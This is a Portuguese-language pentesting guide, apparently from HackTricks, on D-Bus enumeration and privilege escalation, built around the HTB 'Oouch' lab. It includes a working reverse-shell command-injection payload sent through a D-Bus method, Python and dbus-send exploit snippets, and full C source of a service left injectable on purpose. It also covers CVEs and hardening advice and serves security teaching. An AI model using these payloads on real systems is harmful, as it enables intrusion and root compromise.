# <span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>Escalonamento de privilégios por enumeração de D-Bus e injeção de comandos

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="gui-enumeration"></span>**Enumeração pela GUI**

O D-Bus é utilizado como mediador de comunicação entre processos (IPC) em ambientes de desktop Ubuntu. No Ubuntu, observa-se a operação simultânea de vários barramentos de mensagens: o barramento do sistema, utilizado principalmente por **serviços privilegiados para expor serviços relevantes em todo o sistema**, e um barramento de sessão para cada usuário conectado, que expõe serviços relevantes apenas para esse usuário específico. O foco aqui está principalmente no barramento do sistema, devido à sua associação com serviços executados com privilégios elevados (por exemplo, root), já que nosso objetivo é elevar privilégios. Observe que a arquitetura do D-Bus utiliza um “roteador” por barramento de sessão, responsável por redirecionar as mensagens dos clientes aos serviços apropriados, com base no endereço especificado pelos clientes para o serviço com o qual desejam se comunicar.<sup>[[1]](#references)</sup>

Os serviços no D-Bus são definidos pelos **objetos** e pelas **interfaces** que expõem. Os objetos podem ser comparados a instâncias de classe em linguagens OOP convencionais, sendo cada instância identificada exclusivamente por um **caminho de objeto**. Esse caminho, semelhante a um caminho de sistema de arquivos, identifica exclusivamente cada objeto exposto pelo serviço. Uma interface importante para fins de pesquisa é a **org.freedesktop.DBus.Introspectable** , que possui um único método, Introspect. Esse método retorna uma representação XML dos métodos, sinais e propriedades compatíveis com o objeto; aqui, o foco está nos métodos, omitindo-se propriedades e sinais.

Para se comunicar com a interface D-Bus, foram usadas duas ferramentas: uma ferramenta de CLI chamada **gdbus** , para invocar facilmente em scripts os métodos expostos pelo D-Bus, e o [**D-Feet**](https://wiki.gnome.org/Apps/DFeet), uma ferramenta de GUI baseada em Python, projetada para enumerar os serviços disponíveis em cada barramento e exibir os objetos contidos em cada serviço.

```bash
sudo apt-get install d-feet
```

Se estiver verificando o **barramento de sessão**, confirme primeiro o endereço atual:

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

Na primeira imagem, são exibidos os serviços registrados no barramento do sistema D-Bus, com **org.debin.apt** especificamente destacado após a seleção do botão System Bus. O D-Feet consulta esse serviço em busca de objetos, exibindo as interfaces, os métodos, as propriedades e os sinais dos objetos selecionados, como mostrado na segunda imagem. A assinatura de cada método também é detalhada.

Um recurso notável é a exibição do **identificador do processo (pid)** e da **linha de comando** do serviço, útil para confirmar se ele é executado com privilégios elevados, algo importante para a relevância da pesquisa.

**O D-Feet também permite invocar métodos**: os usuários podem inserir expressões Python como parâmetros, que o D-Feet converte em tipos D-Bus antes de enviá-las ao serviço.

No entanto, observe que **alguns métodos exigem autenticação** antes de permitir sua invocação. Vamos ignorar esses métodos, já que nosso objetivo é elevar nossos privilégios sem credenciais.

Observe também que alguns serviços consultam outro serviço D-Bus chamado org.freedeskto.PolicyKit1 para saber se um usuário deve ou não ter permissão para executar determinadas ações.

## <span class="translation-source-anchor" id="cmd-line-enumeration"></span>**Enumeração pela linha de comando**

### <span class="translation-source-anchor" id="list-service-objects"></span>Listar objetos de serviço

É possível listar as interfaces D-Bus abertas com:

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

Os serviços marcados como **`(activatable)`** são especialmente interessantes porque **ainda não estão em execução**, mas uma solicitação pelo barramento pode iniciá-los sob demanda. Não pare em `busctl list`; associe esses nomes aos binários reais que eles executariam.

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

Isso informa rapidamente qual caminho `Exec=` será iniciado para um nome ativável e com qual identidade. Se o binário ou sua cadeia de execução estiver mal protegido, um serviço inativo ainda pode se tornar um caminho para escalonamento de privilégios.

Para um serviço privilegiado de criação de imagens USB, correlacione seu nome no barramento do sistema com a política **efetiva** para a ação de gravação de imagens. Uma regra legada do fornecedor pode conceder a um grupo Unix administrativo `ResultActive=yes` sem solicitar senha; confirme que a conta atual pertence a esse grupo, que a sessão está ativa, que a regra está realmente carregada e não foi substituída, e que o auxiliar instalado ainda aceita caminhos de origem e destino escolhidos pelo chamador. O descritor do serviço ou, por si só, uma versão antiga do pacote não comprova acesso arbitrário a arquivos. A ausência de um descritor de ativação também não descarta a possibilidade de já haver um serviço em execução. Inspecione os arquivos fixos de política e de serviço sem invocar o método de gravação de imagens; consulte a [análise original do serviço](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/).

#### <span class="translation-source-anchor" id="connections"></span>Conexões

[Da Wikipédia:](https://en.wikipedia.org/wiki/D-Bus) Quando um processo estabelece uma conexão com um barramento, o barramento atribui à conexão um nome especial, chamado _nome de conexão exclusivo_. Os nomes de barramento desse tipo são imutáveis — há garantia de que não mudarão enquanto a conexão existir — e, mais importante, não podem ser reutilizados durante a vida útil do barramento. Isso significa que nenhuma outra conexão com esse barramento jamais receberá um nome de conexão exclusivo igual, mesmo que o mesmo processo encerre a conexão com o barramento e crie outra. Os nomes de conexão exclusivos são facilmente reconhecíveis porque começam com o caractere de dois-pontos, que de outra forma é proibido.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="service-object-info"></span>Informações sobre o objeto do serviço

Em seguida, você pode obter algumas informações sobre a interface com:

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

Correlacione também o nome no barramento com sua unidade `systemd` e o caminho do executável:

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

Isso responde à questão operacional importante durante a escalada de privilégios: **se uma chamada de método for bem-sucedida, qual binário real e qual unidade executarão a ação?**

### <span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>Listar interfaces de um objeto de serviço

Você precisa ter permissões suficientes.

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>Inspecionar a interface de um objeto de serviço

Observe que, neste exemplo, foi selecionada a interface mais recente descoberta usando o parâmetro `tree` (_consulte a seção anterior_):

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

Observe o método `.Block` da interface `htb.oouch.Block` (aquela que nos interessa). O "s" nas outras colunas pode indicar que ele espera uma string.

Antes de tentar algo perigoso, valide primeiro um método **voltado à leitura** ou que apresente baixo risco. Isso distingue claramente três casos: sintaxe incorreta, método acessível mas negado, ou método acessível e permitido.

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>Correlacionar métodos D-Bus com políticas e ações

A introspecção diz **o que** você pode chamar, mas não diz **por que** uma chamada é permitida ou negada. Para uma triagem real de escalação de privilégios, normalmente é preciso inspecionar **três camadas em conjunto**:

1. **Metadados de ativação** (arquivos `.service` ou `SystemdService=`) para descobrir qual binário e unidade serão realmente executados.
2. **Política XML do D-Bus** (`/etc/dbus-1/system.d/`, `/usr/share/dbus-1/system.d/`) para descobrir quem pode `own`, `send_destination` ou `receive_sender`.
3. **Arquivos de ações do Polkit** (`/usr/share/polkit-1/actions/*.policy`) para descobrir o modelo de autorização padrão (`allow_active`, `allow_inactive`, `auth_admin`, `auth_self`, `org.freedesktop.policykit.imply`).

Comandos úteis:

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

**Não** presuma uma correspondência 1:1 entre um método D-Bus e uma ação do Polkit. O mesmo método pode escolher uma ação diferente dependendo do objeto que está sendo modificado ou do contexto de execução. Portanto, o fluxo de trabalho prático é:

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose` e grep nos arquivos `.policy` relevantes
3. sondagens ao vivo de baixo risco com `busctl call`, `gdbus call` ou `dbusmap --enable-probes --null-agent`

Serviços proxy ou de compatibilidade merecem atenção extra. Um **proxy executado como root** que encaminha solicitações para outro serviço D-Bus por meio da própria conexão pré-estabelecida pode, acidentalmente, fazer com que o serviço de backend trate todas as solicitações como se viessem do UID 0, a menos que a identidade do chamador original seja validada novamente.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="monitorcapture-interface"></span>Interface de monitoramento/captura

Com privilégios suficientes (apenas os privilégios `send_destination` e `receive_sender` não bastam), você pode **monitorar uma comunicação D-Bus**.

Para **monitorar** uma **comunicação** , você precisará ser **root.** Se ainda tiver problemas mesmo como root, consulte [https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) e [https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus)

> [!WARNING]
> Se você souber como configurar um arquivo de configuração do D-Bus para **permitir que usuários sem privilégios farejem** a comunicação, **entre em contato comigo**!

Diferentes formas de monitorar:

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

No exemplo a seguir, a interface `htb.oouch.Block` é monitorada e **a mensagem "**_**lalalalal**_**" é enviada por meio de uma falha de comunicação**:

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

Você pode usar `capture` em vez de `monitor` para salvar os resultados em um arquivo **pcapng** que o Wireshark pode abrir:

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="filtering-all-the-noise"></span>Filtrando todo o ruído <a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

Se houver informação demais no barramento, passe uma regra de correspondência como esta:

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

É possível especificar várias regras. Se uma mensagem corresponder a _qualquer_ uma delas, ela será exibida. Assim:

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

Consulte a [documentação do D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html) para obter mais informações sobre a sintaxe das regras de correspondência.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="more"></span>Mais

`busctl` tem ainda mais opções; [**veja todas aqui**](https://www.freedesktop.org/software/systemd/man/busctl.html).

## <span class="translation-source-anchor" id="vulnerable-scenario"></span>**Cenário vulnerável**

Como usuário **qtc dentro do host "oouch" do HTB** , você pode encontrar um **arquivo de configuração D-Bus inesperado** localizado em _/etc/dbus-1/system.d/htb.oouch.Block.conf_:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

Observe na configuração anterior que **você precisará ser o usuário `root` ou `www-data` para enviar e receber informações** por meio dessa comunicação D-BUS.

Como usuário **qtc** dentro do contêiner Docker **aeb4525789d8** , você pode encontrar código relacionado ao D-Bus no arquivo _/code/oouch/routes.py._ Este é o código interessante:

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

Como você pode ver, ele está **se conectando a uma interface D-Bus** e enviando o "client_ip" para a **função "Block"** .

Do outro lado da conexão D-Bus, há um binário compilado em C em execução. Este código está **escutando** na conexão D-Bus **por endereços IP e chamando o iptables por meio da função `system`** para bloquear o endereço IP fornecido.\
**A chamada a `system` é vulnerável intencionalmente à injeção de comandos**; portanto, uma carga como a seguinte criará um shell reverso: `;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="exploit-it"></span>Explore-a

No final desta página, você encontrará o **código C completo da aplicação D-Bus**. Nele, entre as linhas 91 e 97, você pode encontrar **como o `D-Bus object path`** **e o `interface name`** são **registrados**. Essas informações serão necessárias para enviar informações à conexão D-Bus:

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

Além disso, na linha 57, você pode ver que **o único método registrado** para essa comunicação D-Bus é chamado `Block`(_**Por isso, na seção seguinte, as cargas serão enviadas ao objeto de serviço `htb.oouch.Block`, à interface `/htb/oouch/Block` e ao método `Block`**_):

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

O código Python a seguir enviará a carga à conexão D-Bus para o método `Block` por meio de `block_iface.Block(runme)` (_observe que ele foi extraído do trecho de código anterior_):

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl e dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- `dbus-send` é uma ferramenta usada para enviar mensagens ao “Message Bus”
- Message Bus – um software usado pelos sistemas para facilitar a comunicação entre aplicativos. Está relacionado à Message Queue (na qual as mensagens são ordenadas em sequência), mas no Message Bus as mensagens são enviadas em um modelo de assinatura e também muito rapidamente.
- A opção “-system” é usada para indicar que se trata de uma mensagem do sistema, e não de uma mensagem de sessão (por padrão).
- A opção “–print-reply” é usada para imprimir nossa mensagem adequadamente e receber quaisquer respostas em um formato legível por humanos.
- “–dest=Dbus-Interface-Block” é o endereço da interface D-Bus.
- “–string:” – tipo de mensagem que queremos enviar à interface. Há vários formatos para enviar mensagens, como double, bytes, booleanos, int e objpath. Dentre eles, o “caminho do objeto” é útil quando queremos enviar o caminho de um arquivo para a interface D-Bus. Neste caso, podemos usar um arquivo especial (FIFO) para passar um comando à interface usando o nome de um arquivo. “string:;” – Isso serve para chamar novamente o caminho do objeto, onde colocamos o arquivo/comando de shell reverso FIFO.

_Observe que, em `htb.oouch.Block.Block`, a primeira parte (`htb.oouch.Block`) faz referência ao objeto de serviço, e a última parte (`.Block`) faz referência ao nome do método._

### <span class="translation-source-anchor" id="c-code"></span>Código C

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>Ferramentas auxiliares para enumeração automatizada (2023-2025)

A enumeração manual de uma grande superfície de ataque D-Bus com `busctl`/`gdbus` rapidamente se torna trabalhosa. Dois pequenos utilitários FOSS lançados nos últimos anos podem agilizar o trabalho durante operações de red team ou competições CTF:

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap ("Nmap para D-Bus")
* Autor: @taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* Escrito em C; binário estático único (<50 kB) que percorre todos os caminhos de objetos, obtém o XML de `Introspect` e mapeia cada um para o PID/UID correspondente.<sup>[[5]](#references)</sup>
* Opções úteis:
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* A ferramenta marca nomes conhecidos desprotegidos com `!`, revelando instantaneamente os serviços que você pode *assumir* (tomar o controle) ou as chamadas de método acessíveis a partir de um shell sem privilégios.

### uptux.py
* Autor: @initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* Script que usa apenas Python e procura caminhos *graváveis* em unidades systemd **e** arquivos de política D-Bus permissivos demais (por exemplo, `send_destination="*"`).<sup>[[6]](#references)</sup>
* Uso rápido:
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* O módulo D-Bus pesquisa os diretórios abaixo e destaca qualquer serviço que possa ser falsificado ou sequestrado por um usuário comum:
  * `/etc/dbus-1/system.d/` e `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/` (substituições do fornecedor)

---

## <span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>Vulnerabilidades notáveis de escalação de privilégios no D-Bus (2024-2025)

Acompanhar os CVEs publicados recentemente ajuda a identificar padrões inseguros semelhantes em código personalizado. Dois bons exemplos recentes são:<sup>[[2]](#references)[[3]](#references)</sup>

| Ano | CVE | Componente | Causa raiz | Lição ofensiva |
|------|-----|-----------|------------|------------------|
| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | O serviço executado como root expunha uma interface D-Bus que usuários sem privilégios podiam reconfigurar, inclusive carregando comportamentos de macros controlados por um atacante. | Se um daemon expõe **gerenciamento de dispositivos/perfis/configuração** no barramento do sistema, trate os recursos de configuração gravável e de macros como primitivas de execução de código, não apenas como "configurações". |
| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | Um proxy de compatibilidade executado como root encaminhava solicitações para serviços de backend sem preservar o contexto de segurança do chamador original, fazendo com que os backends confiassem no proxy como UID 0. | Trate os serviços D-Bus de **proxy / ponte / compatibilidade** como uma classe de falhas distinta: se eles retransmitem chamadas privilegiadas, verifique como o UID/contexto do Polkit do chamador chega ao backend. |

Padrões a observar:
1. O serviço é executado **como root no barramento do sistema**.
2. Ou **não há verificação de autorização**, ou a verificação é feita em relação ao **alvo errado**.
3. O método acessível acaba alterando o estado do sistema: instalação de pacotes, alterações de usuários/grupos, configuração do carregador de inicialização, atualizações de perfil de dispositivo, gravações de arquivos ou execução direta de comandos.

Use `dbusmap --enable-probes` ou uma chamada manual com `busctl call` para confirmar se um método está acessível; em seguida, inspecione o XML de políticas do serviço e as ações do Polkit para entender **qual alvo** está sendo efetivamente autorizado.

---

## <span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>Medidas rápidas para reforço e detecção

* Procure políticas com permissões de gravação para todos ou permissões abertas de *envio/recebimento*:
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
* Exija Polkit para métodos perigosos — até mesmo proxies *root* devem passar o PID do *chamador* para `polkit_authority_check_authorization_sync()` em vez do próprio PID.
* Reduza os privilégios em auxiliares de longa duração (use `sd_pid_get_owner_uid()` para mudar de namespace após conectar-se ao barramento).
* Se não puder remover um serviço, ao menos *restrinja seu escopo* a um grupo Unix dedicado e limite o acesso na política XML.
* Blue team: capture o barramento do sistema com `busctl capture > /var/log/dbus_$(date +%F).pcapng` e importe-o para o Wireshark para detectar anomalias.

---

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Elevação de privilégios do USBCreator por D-Bus no Ubuntu Desktop](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752: serviço D-Bus permite configuração por qualquer usuário sem privilégios](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy: desvio de autenticação no serviço de proxy D-Bus do Deepin (CVE-2025-23222)](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus - Wikipédia](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap - "Nmap para D-Bus"](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org - documentação do D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
